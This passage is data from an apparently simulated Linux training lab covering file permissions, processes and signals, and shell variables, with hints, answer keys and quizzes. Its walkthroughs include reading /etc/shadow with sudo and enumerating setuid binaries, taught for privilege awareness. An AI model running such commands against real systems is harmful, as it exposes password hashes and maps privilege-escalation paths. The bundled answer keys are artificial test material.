sure. <code>sudo -i</code> opens a root shell, and the prompt changes from <code>$</code> to <code>#</code>. Leave it as soon as you are done.",answer:{cmds:["sudo -i","whoami","exit"]},titleHtml:"Become root, look at who you are, then go back to being yourself",detailHtml:"<code>sudo -i</code>, <code>whoami</code>, <code>exit</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does `chmod 750 script.sh` allow?",options:["Group can change it","Owner everything, group read and run, others nothing","Owner read only","Everyone can run it"],correct:1,explanation:"7 is 4+2+1, 5 is 4+1 and 0 is nothing.",promptHtml:"What does <code>chmod 750 script.sh</code> allow?",optionsHtml:["Group can change it","Owner everything, group read and run, others nothing","Owner read only","Everyone can run it"],explHtml:"7 is 4+2+1, 5 is 4+1 and 0 is nothing."},{id:"q2",prompt:"Why is `chmod 777` nearly always the wrong fix?",options:["It is slow","It lets every user and every hacked service change the file","It removes the owner","It does not work on folders"],correct:1,explanation:"Find out who needs access and give it to that user or group only.",promptHtml:"Why is <code>chmod 777</code> nearly always the wrong fix?",optionsHtml:["It is slow","It lets every user and every hacked service change the file","It removes the owner","It does not work on folders"],explHtml:"Find out who needs access and give it to that user or group only."},{id:"q3",prompt:"On a folder what does execute mean?",options:["You may enter it and reach what is inside","Nothing","The folder can be run","You may delete it"],correct:0,explanation:"Read lets you list the names. Execute lets you go in.",promptHtml:"On a folder what does execute mean?",optionsHtml:["You may enter it and reach what is inside","Nothing","The folder can be run","You may delete it"],explHtml:"Read lets you list the names. Execute lets you go in."},{id:"q4",prompt:"Why do attackers look for setuid programs?",options:["They hold passwords","A flaw in one can give them root","They are hidden","They are fast"],correct:1,explanation:"The program runs with its owner's rights no matter who starts it.",promptHtml:"Why do attackers look for setuid programs?",optionsHtml:["They hold passwords","A flaw in one can give them root","They are hidden","They are fast"],explHtml:"The program runs with its owner&#39;s rights no matter who starts it."}],groups:[{title:"Who are you?",checks:["id"]},{title:"Read and set permissions",checks:["calc","x","key"]},{title:"Fix real mistakes",checks:["ww","fix","own"]},{title:"With great power",checks:["shadow","suid","umask","root"]}],walk:`<ol>
<li><code>id</code>: you are in analysts. <code>grep analysts /etc/group</code></li>
<li>Open the Permission Calculator and set 640.</li>
<li><code>chmod +x report.sh</code>, then <code>./report.sh</code></li>
<li><code>chmod 600 keys/id_backup</code></li>
<li><code>find /srv -type f -perm -o+w</code>: payments.csv</li>
<li><code>sudo chmod o-w /srv/share/payments.csv</code></li>
<li><code>sudo chown www-data:www-data /srv/www/intranet/upload</code></li>
<li><code>cat /etc/shadow</code>, then <code>sudo cat /etc/shadow</code></li>
<li><code>find / -type f -perm -4000 2&gt;/dev/null | wc -l</code>: 3</li>
<li><code>umask 077</code>, then <code>touch diary.txt</code></li>
<li><code>sudo -i</code>, <code>whoami</code>, <code>exit</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How Linux decides who may do what</li>
<li>How to say it in letters and in numbers</li>
<li>Which mistakes attackers hope for</li>
</ul>
<h2 id="s-users-and-groups">Users and groups</h2>
<p>Every user has a number (<strong>UID</strong>) and belongs to one or more <strong>groups</strong>. Root is number 0 and may do everything.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>File</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/etc/passwd</code></td>
<td>Users, home folders, shells. Anyone can read it. No passwords inside</td>
</tr>
<tr>
<td><code>/etc/shadow</code></td>
<td>Password hashes. Only root</td>
</tr>
<tr>
<td><code>/etc/group</code></td>
<td>Groups and their members</td>
</tr>
</tbody></table></div>
<p><code>whoami</code>, <code>id</code> and <code>groups</code> tell you about yourself. <code>who</code>, <code>w</code> and <code>last</code> tell you who else is, or was, here.</p>
<h2 id="s-reading-rwxr-x">Reading <code>rwxr-x---</code></h2>
<p>Three blocks of three: <strong>owner</strong>, <strong>group</strong>, <strong>everyone else</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Letter</th>
<th>Number</th>
<th>On a file</th>
<th>On a folder</th>
</tr>
</thead>
<tbody><tr>
<td><code>r</code></td>
<td>4</td>
<td>Read it</td>
<td>List the names</td>
</tr>
<tr>
<td><code>w</code></td>
<td>2</td>
<td>Change it</td>
<td>Add and delete files</td>
</tr>
<tr>
<td><code>x</code></td>
<td>1</td>
<td>Run it</td>
<td>Enter it</td>
</tr>
</tbody></table></div>
<p>Add the numbers in each block: <code>rwx</code> 7, <code>rw-</code> 6, <code>r-x</code> 5, <code>r--</code> 4.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mode</th>
<th>Typical use</th>
</tr>
</thead>
<tbody><tr>
<td><code>644</code></td>
<td>Normal files</td>
</tr>
<tr>
<td><code>755</code></td>
<td>Programs and folders</td>
</tr>
<tr>
<td><code>600</code></td>
<td>Private keys, secrets</td>
</tr>
<tr>
<td><code>700</code></td>
<td>Private folders</td>
</tr>
<tr>
<td><code>640</code></td>
<td>Logs that one group may read</td>
</tr>
</tbody></table></div>
<h2 id="s-changing">Changing</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>chmod 640 f</code></td>
<td>Set the mode with numbers</td>
</tr>
<tr>
<td><code>chmod u+x,o-r f</code></td>
<td>Change it with letters: <code>u</code> owner, <code>g</code> group, <code>o</code> others, <code>a</code> all</td>
</tr>
<tr>
<td><code>chown priya:analysts f</code></td>
<td>Change owner and group. Needs root. <code>-R</code> for a whole folder</td>
</tr>
<tr>
<td><code>chgrp analysts f</code></td>
<td>Change only the group</td>
</tr>
<tr>
<td><code>umask 077</code></td>
<td>Which rights to leave out on new files</td>
</tr>
<tr>
<td><code>passwd</code></td>
<td>Change a password</td>
</tr>
</tbody></table></div>
<h2 id="s-special-bits">Special bits</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Bit</th>
<th>Looks like</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td>setuid, 4000</td>
<td><code>rws------</code></td>
<td>Runs as the file&#39;s owner. <code>passwd</code> needs it to change <code>/etc/shadow</code></td>
</tr>
<tr>
<td>setgid, 2000</td>
<td><code>rwxrws---</code></td>
<td>On a folder: new files keep the folder&#39;s group</td>
</tr>
<tr>
<td>sticky, 1000</td>
<td><code>rwxrwxrwt</code></td>
<td>On <code>/tmp</code>: you may delete only your own files</td>
</tr>
</tbody></table></div>
<h2 id="s-root-with-care">Root, with care</h2>
<ul>
<li><code>sudo command</code> runs one command as root, and writes it to the log. Prefer this.</li>
<li><code>sudo -l</code> shows what you may do.</li>
<li><code>sudo -i</code> and <code>su -</code> open a root shell. Leave with <code>exit</code> when you are done.</li>
</ul>
<p><strong>Least privilege</strong> means giving each person and program exactly what they need. It is the cheapest protection there is.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/732.html" target="_blank" rel="noopener noreferrer">CWE-732: Incorrect Permission Assignment</a></li>
<li><a href="https://attack.mitre.org/techniques/T1548/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1548.001: Setuid and Setgid</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"staple",title:"Correct horse",story:"You guessed or set a password. Four random words are easier to remember and much harder to crack than one short word with a number at the end.",clue:"Change a password.",when:"passwd-set",link:["The famous horse","https://xkcd.com/936/"],clueHtml:"Change a password."},{id:"incident",title:"This incident will be reported",story:"To whom? By default it goes to the log, and sometimes in a mail to root. On a well-run network, someone in security really does see it.",clue:"Give priya a new password, become her, then try sudo.",raised:!0,link:["The naughty list","https://xkcd.com/838/"],clueHtml:"Give priya a new password, become her, then try sudo."},{id:"beast",title:"The permission of the beast",story:"666 lets everybody read and change a file. That is a bad idea even if you are not superstitious. 777 is worse: then everybody may run it as well.",clue:"Give a file the devil's number.",when:"tried(/\\bchmod\\b.*\\b0?666\\b/)",link:["That number","https://en.wikipedia.org/wiki/Number_of_the_beast"],clueHtml:"Give a file the devil&#39;s number."}]},{schema_version:1,id:"10-processes-and-jobs",title:"Processes, jobs and system health",summary:"See what is running and how full the machine is, stop what should not be, and keep long jobs alive after you leave.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","processes","signals","jobs"],objectives:["Read ps and top","Stop processes with the right signal","Run jobs in the background","Check disk and memory"],standards:{mitre_attack:["T1057","T1496"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","taskmgr","guide"],open:["terminal"],procs:[{pid:3301,user:"marcus",name:"reindex",cmd:"/opt/tools/reindex --all --forever",cpu:96.4,mem:6.1,rss:244120,vsz:512e3,stat:"R",time:"211:07",start:"Nov17",stubborn:!0},{pid:3410,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot north",start:"Nov12",rss:5100},{pid:3411,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot south",start:"Nov12",rss:5100},{pid:3412,user:"learner",name:"oldsync",cmd:"/home/learner/bin/oldsync --depot east",start:"Nov12",rss:5100}]},checks:[{id:"ps",title:"What is the process ID of the nginx master process?",detail:"`ps aux | grep nginx`",type:"answer_submitted",prompt:"PID",accept:["934"],see:{t:"Looking",id:"s-looking"},near:[{k:"ans",v:"936",html:"That is a worker. You want the line that says master."},{k:"ans",v:"937",html:"That is a worker. You want the line that says master."}],hints:["List everything, then keep only the lines about nginx.","<code>ps aux | grep nginx</code> shows three of them. One says &quot;master&quot;.","The number in the second column of that line is <strong>934</strong>."],learnHtml:"Every running program has a number, its <strong>PID</strong>. <code>ps aux</code> lists all of them, and <code>| grep word</code> keeps the lines you want. The PID is in the second column.",answer:{v:"934"},titleHtml:"What is the process ID of the nginx master process?",detailHtml:"<code>ps aux | grep nginx</code>"},{id:"tree",title:"Draw the tree of processes",type:"simulated_state",condition:"ran(pstree) || typed(/^ps .*(f|--forest)/)",see:{t:"Looking",id:"s-looking"},near:[],hints:["The command is <code>ps</code> and <code>tree</code> in one word.","It needs no options.","Type <code>pstree</code>. You can also use <code>ps aux --forest</code>."],learnHtml:"Every process was started by another one. <code>pstree</code> draws the family, with process 1 at the top.",answer:{cmds:["pstree"]},titleHtml:"Draw the tree of processes"},{id:"top",title:"Something is using almost a whole CPU core. What is it called?",type:"answer_submitted",prompt:"Process name",accept:["reindex","/opt/tools/reindex"],see:{t:"Looking",id:"s-looking"},near:[{k:"ans",v:"harbour-sync",html:"That one is a little busy, but not close to a whole core. Look at the first row."}],hints:["There is a live list with the busiest process first.","Type <code>top</code>. Look at the first row, in the column COMMAND. Leave with <code>q</code>.","It is <strong>reindex</strong>, with about 96%."],learnHtml:"<code>top</code> is a live list, with the busiest process first. It updates by itself until you press <code>q</code>.",answer:{v:"reindex"},titleHtml:"Something is using almost a whole CPU core. What is it called?"},{id:"who",title:"Which user started it?",type:"answer_submitted",prompt:"User",accept:["marcus"],see:{t:"Looking",id:"s-looking"},near:[],hints:["In the same list, look for the column USER.","<code>ps aux | grep reindex</code> shows it too. The user is the first word.","It belongs to <strong>marcus</strong>. On a real server, you would ask him before you stop it."],learnHtml:"Before you stop something, find out whose it is. It may be important to them. The USER column tells you.",answer:{v:"marcus"},titleHtml:"Which user started it?"},{id:"kill9",title:"Stop it. A polite request will not be enough",detail:"It belongs to somebody else, so use `sudo`. Try `kill` first, then `kill -9`.",type:"simulated_state",condition:"noproc(reindex)",see:{t:"Signals",id:"s-signals"},near:[{k:"cmd",re:"^kill .*3301",fl:"",html:"It belongs to marcus, so you are not allowed. Put <code>sudo</code> in front."},{k:"cmd",re:"^sudo kill (-15 )?3301",fl:"",html:"It ignored the polite request. Now use <code>-9</code>."}],hints:["You need its PID. Find it with <code>pgrep reindex</code> or in <code>top</code>.","Try the polite way first: <code>sudo kill</code> and the number. Then check with <code>pgrep reindex</code> whether it is gone.","It ignores you, so type <code>sudo kill -9 3301</code>. The password is <code>shellschool</code>."],learnHtml:"<code>kill</code> sends a <strong>signal</strong>. The normal one asks politely, so the program can save its work. Some programs ignore it. <code>-9</code> cannot be ignored, because the kernel does it.",answer:{cmds:["sudo kill -9 3301"]},titleHtml:"Stop it. A polite request will not be enough",detailHtml:"It belongs to somebody else, so use <code>sudo</code>. Try <code>kill</code> first, then <code>kill -9</code>."},{id:"pkill",title:"Three copies of `oldsync` are left over from last week. Stop all of them with one command",detail:"`pkill` or `killall` works by name.",type:"simulated_state",condition:"noproc(oldsync) && typed(/^(pkill|killall) /)",see:{t:"Signals",id:"s-signals"},near:[{k:"cmd",re:"^kill ",fl:"",html:"That works one at a time. <code>pkill oldsync</code> stops all of them at once."}],hints:["You could look up three numbers. Or you use the name.","Check what matches with <code>pgrep -l oldsync</code>. Then use the command that kills by name.","<code>pkill oldsync</code>"],learnHtml:"Finding three PIDs by hand is slow. <code>pkill name</code> stops every process with that name. Check first with <code>pgrep -l name</code>, because it takes everything that matches.",answer:{cmds:["pkill oldsync"]},titleHtml:"Three copies of <code>oldsync</code> are left over from last week. Stop all of them with one command",detailHtml:"<code>pkill</code> or <code>killall</code> works by name."},{id:"bg",title:"Start `sleep 300` in the background, then list your jobs",detail:"`&` at the end, then `jobs`.",type:"simulated_state",condition:"job-bg && ran(jobs)",see:{t:"Jobs",id:"s-jobs"},near:[{k:"cmd",re:"^sleep 300$",fl:"",html:"That blocks the terminal. Stop it with Ctrl+C, and add <code>&amp;</code> at the end."},{k:"cmd",re:"^sleep 300 ?&",fl:"",html:"It is running in the background. Now type <code>jobs</code> to see it."}],hints:["One character at the end sends it to the background.","It is <code>&amp;</code>. Then ask for the list of your jobs.","<code>sleep 300 &amp;</code>, then <code>jobs</code>"],learnHtml:"A long command blocks your terminal. Put <code>&amp;</code> at the end, and it runs in the background while you carry on. <code>sleep</code> does nothing for a number of seconds, so it is good for practice.",answer:{cmds:["sleep 300 &","jobs"]},titleHtml:"Start <code>sleep 300</code> in the background, then list your jobs",detailHtml:"<code>&amp;</code> at the end, then <code>jobs</code>."},{id:"stop",title:"Start `sleep 200` normally, pause it with Ctrl+Z, and let it continue in the background",type:"simulated_state",condition:"ctrlz && ran(bg)",see:{t:"Jobs",id:"s-jobs"},near:[{k:"if",cond:"ctrlz && !ran(bg)",html:"It is paused now, not running. Type <code>bg</code> to let it continue."}],hints:["Start it without the <code>&amp;</code>. Your terminal is blocked now.","Ctrl+Z pauses it. It says &quot;Stopped&quot;. Now let it go on in the background.","<code>sleep 200</code>, Ctrl+Z, <code>bg</code>"],learnHtml:"You forgot the <code>&amp;</code>? Ctrl+Z pauses the program and gives you the prompt back. <code>bg</code> lets it continue in the background.",answer:{steps:["<code>sleep 200</code>, Ctrl+Z, <code>bg</code>"]},titleHtml:"Start <code>sleep 200</code> normally, pause it with Ctrl+Z, and let it continue in the background"},{id:"fg",title:"Bring a job back with `fg` and end it with Ctrl+C",type:"simulated_state",condition:"tried(/^fg/) && ctrlc",see:{t:"Jobs",id:"s-jobs"},near:[{k:"cmd",re:"^fg",fl:"",html:"It is in front now. Press Ctrl+C to end it."}],hints:["<code>bg</code> is for background. What could the other one be called?","<code>fg</code> is for foreground. After that, Ctrl+C reaches the program.","Type <code>fg</code>, then press Ctrl+C."],learnHtml:"<code>fg</code> brings a background job back to the front, where Ctrl+C can reach it.",answer:{steps:["Type <code>fg</code>, then press Ctrl+C."]},titleHtml:"Bring a job back with <code>fg</code> and end it with Ctrl+C"},{id:"nohup",title:"Start `sleep 500` so that it survives when you log out",detail:"`nohup command &`",type:"simulated_state",condition:"typed(/^nohup .*&\\s*$/)",see:{t:"Jobs",id:"s-jobs"},near:[{k:"cmd",re:"^nohup [^&]*$",fl:"",html:"That holds your terminal. Stop it with Ctrl+C, and add <code>&amp;</code> at the end."},{k:"cmd",re:"^sleep 500",fl:"",html:"Put <code>nohup</code> in front, so that it survives."}],hints:["The name means &quot;no hang-up&quot;.","It goes in front of the command, and the <code>&amp;</code> still goes at the end.","<code>nohup sleep 500 &amp;</code>"],learnHtml:"When you log out, your programs get a hang-up signal and stop. <code>nohup</code> protects them from it.",answer:{cmds:["nohup sleep 500 &"]},titleHtml:"Start <code>sleep 500</code> so that it survives when you log out",detailHtml:"<code>nohup command &amp;</code>"},{id:"nice",title:"Run something with a lower priority",detail:"`nice -n 10 command`",type:"simulated_state",condition:"ran(nice) || ran(renice)",see:{t:"Priority and time",id:"s-priority-and-time"},near:[{k:"prog",name:"nice"}],hints:["The command is called <code>nice</code>, because it is nice to the others.","<code>-n</code> and a number, then the command. Higher means more patient.","<code>nice -n 10 ls</code>"],learnHtml:"A backup should not slow down everybody else. A higher <strong>nice</strong> value means &quot;I can wait&quot;. 0 is normal, and 19 is the most patient.",answer:{cmds:["nice -n 10 ls"]},titleHtml:"Run something with a lower priority",detailHtml:"<code>nice -n 10 command</code>"},{id:"df",title:"How full is the main disk, the one mounted on `/`?",detail:"`df -h` lists every file system.",type:"answer_submitted",prompt:"Percent used",accept:["78","78%"],see:{t:"Is the machine healthy?",id:"s-is-the-machine-healthy"},near:[{k:"ans",v:"19",html:"That is /srv. Look at the row whose last column is just a slash."},{k:"ans",v:"30",html:"That is how many GB are used. The percentage is in the column Use%."}],hints:["&quot;df&quot; stands for &quot;disk free&quot;.","<code>df -h</code> prints a table. The main disk is the row where the last column is only <code>/</code>.","It is <strong>78</strong>% full. Many teams set an alarm at 80%."],learnHtml:"A full disk breaks servers in strange ways, so check it early. <code>-h</code> makes the numbers readable. Look at the row whose last column is <code>/</code>.",answer:{v:"78"},titleHtml:"How full is the main disk, the one mounted on <code>/</code>?",detailHtml:"<code>df -h</code> lists every file system."},{id:"du",title:"Find out which folder in `/var` is the largest, and how much memory is free",detail:"`du -sh /var/* | sort -h`, then `free -h`.",type:"simulated_state",condition:"typed(/^(sudo )?du /) && ran(free)",see:{t:"Is the machine healthy?",id:"s-is-the-machine-healthy"},near:[{k:"cmd",re:"^du ",fl:"",html:"Good. Now look at the memory with <code>free -h</code>."},{k:"cmd",re:"^free",fl:"",html:"That is the memory. Now measure the folders with <code>du -sh /var/*</code>."}],hints:["Two commands: one for folders, one for memory.","&quot;du&quot; stands for &quot;disk usage&quot;. <code>du -sh /var/*</code> measures each folder, and <code>| sort -h</code> puts the largest last.","<code>du -sh /var/* | sort -h</code>, then <code>free -h</code>"],learnHtml:"<code>du</code> measures folders, and <code>-s</code> gives one total for each. For memory, look at <strong>available</strong> in <code>free</code>, not at free: Linux uses spare memory to speed up the disk, and gives it back when needed.",answer:{cmds:["du -sh /var/* | sort -h","free -h"]},titleHtml:"Find out which folder in <code>/var</code> is the largest, and how much memory is free",detailHtml:"<code>du -sh /var/* | sort -h</code>, then <code>free -h</code>."}],flags:[],quiz:[{id:"q1",prompt:"Why try `kill` before `kill -9`?",options:["There is no difference","Signal 15 lets the program save and clean up. Signal 9 does not","Signal 9 needs root","It is shorter"],correct:1,explanation:"Signal 9 is handled by the kernel. The program never gets a chance to react.",promptHtml:"Why try <code>kill</code> before <code>kill -9</code>?",optionsHtml:["There is no difference","Signal 15 lets the program save and clean up. Signal 9 does not","Signal 9 needs root","It is shorter"],explHtml:"Signal 9 is handled by the kernel. The program never gets a chance to react."},{id:"q2",prompt:"What does a load average of 4.0 mean on a computer with 4 cores?",options:["On average all cores are busy and nothing is waiting","It is broken","Four users are logged in","It is 4% busy"],correct:0,explanation:"Compare the load with the number of cores. More than that means things are waiting.",promptHtml:"What does a load average of 4.0 mean on a computer with 4 cores?",optionsHtml:["On average all cores are busy and nothing is waiting","It is broken","Four users are logged in","It is 4% busy"],explHtml:"Compare the load with the number of cores. More than that means things are waiting."},{id:"q3",prompt:"You close an SSH window while a long copy is running. What happens without nohup?",options:["It restarts","It continues","It pauses","It gets a hangup signal and usually stops"],correct:3,explanation:"`nohup`, `tmux` and services exist for this.",promptHtml:"You close an SSH window while a long copy is running. What happens without nohup?",optionsHtml:["It restarts","It continues","It pauses","It gets a hangup signal and usually stops"],explHtml:"<code>nohup</code>, <code>tmux</code> and services exist for this."}],groups:[{title:"See what is running",checks:["ps","tree","top","who"]},{title:"Stop things",checks:["kill9","pkill"]},{title:"Run things in the background",checks:["bg","stop","fg","nohup","nice"]},{title:"Is the machine healthy?",checks:["df","du"]}],walk:`<ol>
<li><code>ps aux | grep nginx</code>: the master is 934.</li>
<li><code>pstree</code></li>
<li><code>top</code>: reindex, by marcus, near 96%. <code>q</code></li>
<li><code>sudo kill 3301</code>. Still there. <code>sudo kill -9 3301</code></li>
<li><code>pkill oldsync</code></li>
<li><code>sleep 300 &amp;</code>, then <code>jobs</code></li>
<li><code>sleep 200</code>, Ctrl+Z, <code>bg</code></li>
<li><code>fg</code>, Ctrl+C</li>
<li><code>nohup sleep 500 &amp;</code></li>
<li><code>nice -n 10 ls</code></li>
<li><code>df -h</code>: 78% on <code>/</code></li>
<li><code>du -sh /var/* | sort -h</code>, then <code>free -h</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to read a process list</li>
<li>How to stop something the right way</li>
<li>How to run several things from one terminal</li>
</ul>
<h2 id="s-looking">Looking</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>ps aux</code></td>
<td>Every process, once</td>
</tr>
<tr>
<td><code>ps -ef</code></td>
<td>The same with parent IDs</td>
</tr>
<tr>
<td><code>ps aux --sort=-%cpu</code></td>
<td>Busiest first</td>
</tr>
<tr>
<td><code>pstree</code></td>
<td>Who started what</td>
</tr>
<tr>
<td><code>top</code></td>
<td>A live view. <code>M</code> sorts by memory, <code>P</code> by CPU, <code>k</code> kills, <code>q</code> leaves</td>
</tr>
<tr>
<td><code>pgrep nginx</code></td>
<td>Only the process IDs</td>
</tr>
<tr>
<td><code>watch -n 2 cmd</code></td>
<td>Repeats a command every two seconds</td>
</tr>
<tr>
<td><code>uptime</code></td>
<td>Load average over 1, 5 and 15 minutes</td>
</tr>
</tbody></table></div>
<p>In <code>ps aux</code>, look at <strong>USER</strong>, <strong>PID</strong>, <strong>%CPU</strong>, <strong>%MEM</strong>, <strong>STAT</strong> and <strong>COMMAND</strong>. STAT <code>R</code> is running, <code>S</code> sleeping, <code>T</code> stopped, <code>Z</code> a zombie: finished, but its parent has not noticed.</p>
<h2 id="s-signals">Signals</h2>
<p><code>kill</code> sends a <strong>signal</strong>. Despite the name, most are polite.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Signal</th>
<th>Name</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td>HUP</td>
<td>The terminal closed. Many services reload their settings</td>
</tr>
<tr>
<td>2</td>
<td>INT</td>
<td>Ctrl+C</td>
</tr>
<tr>
<td>9</td>
<td>KILL</td>
<td>Stop now. Cannot be ignored</td>
</tr>
<tr>
<td>15</td>
<td>TERM</td>
<td>Please finish. The default</td>
</tr>
<tr>
<td>18, 19</td>
<td>CONT, STOP</td>
<td>Continue, pause</td>
</tr>
</tbody></table></div>
<p><code>pkill name</code> and <code>killall name</code> work by name. Check with <code>pgrep -l name</code> first.</p>
<h2 id="s-jobs">Jobs</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cmd &amp;</code></td>
<td>Start in the background</td>
</tr>
<tr>
<td><code>Ctrl+Z</code></td>
<td>Pause what is running</td>
</tr>
<tr>
<td><code>jobs</code></td>
<td>List your jobs</td>
</tr>
<tr>
<td><code>bg</code>, <code>fg</code></td>
<td>Continue in the background, or bring to the front</td>
</tr>
<tr>
<td><code>fg %2</code>, <code>kill %2</code></td>
<td>Pick a job by number</td>
</tr>
<tr>
<td><code>wait</code></td>
<td>Wait for all background jobs</td>
</tr>
<tr>
<td><code>nohup cmd &amp;</code></td>
<td>Keep going after you log out</td>
</tr>
</tbody></table></div>
<h2 id="s-priority-and-time">Priority and time</h2>
<ul>
<li><code>nice -n 10 cmd</code> starts something with lower priority. <code>renice</code> changes it later. Only root may go below zero.</li>
<li><code>time cmd</code> tells you how long it took.</li>
<li><code>timeout 10 cmd</code> stops it after ten seconds.</li>
</ul>
<h2 id="s-is-the-machine-healthy">Is the machine healthy?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Answers</th>
</tr>
</thead>
<tbody><tr>
<td><code>df -h</code></td>
<td>How full is each disk?</td>
</tr>
<tr>
<td><code>du -sh folder</code></td>
<td>How big is this folder? <code>du -sh * | sort -h</code> finds the largest</td>
</tr>
<tr>
<td><code>free -h</code></td>
<td>How much memory is left? Look at the column <strong>available</strong></td>
</tr>
<tr>
<td><code>lsblk</code></td>
<td>Which disks and partitions exist?</td>
</tr>
<tr>
<td><code>lscpu</code></td>
<td>Which processor, and how many cores?</td>
</tr>
</tbody></table></div>
<p>A full disk breaks more servers than attackers do. Databases stop and logs go missing, often in the middle of the night.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://man7.org/linux/man-pages/man7/signal.7.html" target="_blank" rel="noopener noreferrer">Linux manual: signal(7)</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"firstborn",title:"You cannot kill the first one",story:"Process 1 is the ancestor of all the others, and it adopts processes that lose their parent. Linux protects it: even kill -9 from root is ignored. If it ever ends, the kernel stops everything.",clue:"Try to stop the ancestor of all processes.",when:"tried(/^(sudo )?kill\\b.* 1$/)",link:["About process 1","https://en.wikipedia.org/wiki/Init"],clueHtml:"Try to stop the ancestor of all processes."},{id:"offandon",title:"Have you tried turning it off and on again?",story:"Sometimes that is official advice. In 2015 airlines were ordered to restart the power of every Boeing 787 before it had been on for 248 days in a row. A counter would overflow, and the generators could shut down.",clue:"Do what every help desk asks you to do first.",when:"tried(/^(sudo )?(reboot|shutdown|poweroff|halt)\\b/)",link:["The official order","https://www.federalregister.gov/documents/2015/05/01/2015-10066/airworthiness-directives-the-boeing-company-airplanes"],clueHtml:"Do what every help desk asks you to do first."}]},{schema_version:1,id:"11-shell-and-scripts",title:"Your shell and your first scripts",summary:"Shape the shell to fit you, then write three small programs that do real work.",track:"core",difficulty:"intermediate",estimated_minutes:35,tags:["linux","bash","scripting","environment"],objectives:["Use variables and the environment","Make settings permanent","Write scripts with arguments, tests and loops"],standards:{mitre_attack:["T1059.004","T1574.007","T1546.004"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","editor","files","guide"],open:["terminal"],files:[{path:"/home/learner/servers.txt",content:`web01
files01
backup01
`},{path:"/home/learner/reports/monday.txt",content:`all quiet
`},{path:"/home/learner/reports/tuesday.txt",content:`berth 4 door open at night
`},{path:"/home/learner/reports/wednesday.txt",content:`all quiet
`}]},checks:[{id:"var",title:"Store your favourite port in a variable called `PORT` and print it",type:"simulated_state",condition:"typed(/^PORT=\\S+/) && typed(/echo .*\\$\\{?PORT/)",see:{t:"Variables",id:"s-variables"},near:[{k:"cmd",re:"^PORT ",fl:"",html:"No spaces around the <code>=</code>. The shell thinks PORT is a program."},{k:"cmd",re:"^\\$PORT ?=",fl:"",html:"No dollar sign when you set it, only when you read it."},{k:"cmd",re:"^echo PORT",fl:"",html:"That prints the word. Put a dollar sign in front of it."},{k:"cmd",re:"^PORT=\\S+",fl:"",html:"It is stored. Now print it with <code>echo $PORT</code>."}],hints:["Setting it and reading it are two commands.","Set it with <code>NAME=value</code>, without spaces. Read it with a dollar sign: <code>echo $NAME</code>.","<code>PORT=8443</code>, then <code>echo $PORT</code>"],learnHtml:"A <strong>variable</strong> is a name for a value. Write <code>COLOUR=green</code> to set it, and <code>$COLOUR</code> to use it. No spaces around the <code>=</code>, or the shell thinks it is a command.",answer:{cmds:["PORT=8443","echo $PORT"]},titleHtml:"Store your favourite port in a variable called <code>PORT</code> and print it"},{id:"env",title:"Which variable holds the list of folders the shell searches for programs?",detail:"`env` prints them all.",type:"answer_submitted",prompt:"Variable",accept:["PATH","$PATH"],see:{t:"Variables",id:"s-variables"},near:[{k:"ans",v:"HOME",html:"That is your own folder. Look for a list with colons in it."},{k:"ans",v:"PWD",html:"That is where you are now. Look for a list with colons in it."}],hints:["Type <code>env</code> and look for a line with many folders and colons.","It looks like /usr/local/bin:/usr/bin:/bin.","The variable is <strong>PATH</strong>."],learnHtml:"The shell already uses many variables. One of them is a list of folders with colons in between. When you type <code>ls</code>, the shell looks for it in each folder of that list.",answer:{v:"PATH"},titleHtml:"Which variable holds the list of folders the shell searches for programs?",detailHtml:"<code>env</code> prints them all."},{id:"exp",title:"Make `PORT` visible to programs you start",type:"simulated_state",condition:"typed(/^export PORT/)",see:{t:"Variables",id:"s-variables"},near:[{k:"cmd",re:"^export \\$PORT",fl:"",html:"Use the name without the dollar sign: <code>export PORT</code>."}],hints:["One word in front of the name.","You are &quot;exporting&quot; the variable to other programs.","<code>export PORT</code>"],learnHtml:"A variable belongs to this shell only. <code>export</code> passes it on to every program you start from here. You give it the name, not the value.",answer:{cmds:["export PORT"]},titleHtml:"Make <code>PORT</code> visible to programs you start"},{id:"code",title:"Run `ls /nope`, then print its exit code. What is it?",type:"answer_submitted",prompt:"Exit code",accept:["2"],see:{t:"Deciding",id:"s-deciding"},near:[{k:"ans",v:"0",html:"0 means the last command worked. Run <code>ls /nope</code> first, and <code>echo $?</code> right after it."}],hints:["First run the command that fails. Then ask for its code straight away.","The code is in the variable <code>$?</code>. If you run anything in between, it changes.","<code>ls /nope</code>, then <code>echo $?</code>. It is <strong>2</strong>. Every program has its own numbers, but 0 always means success."],learnHtml:"Every command ends with a number that you normally do not see: 0 for success, anything else for a problem. Scripts use it to decide what to do next. It is stored in <code>$?</code> until the next command.",answer:{v:"2"},titleHtml:"Run <code>ls /nope</code>, then print its exit code. What is it?"},{id:"al",title:"Make an alias `logs` that goes to `/var/log`, and make 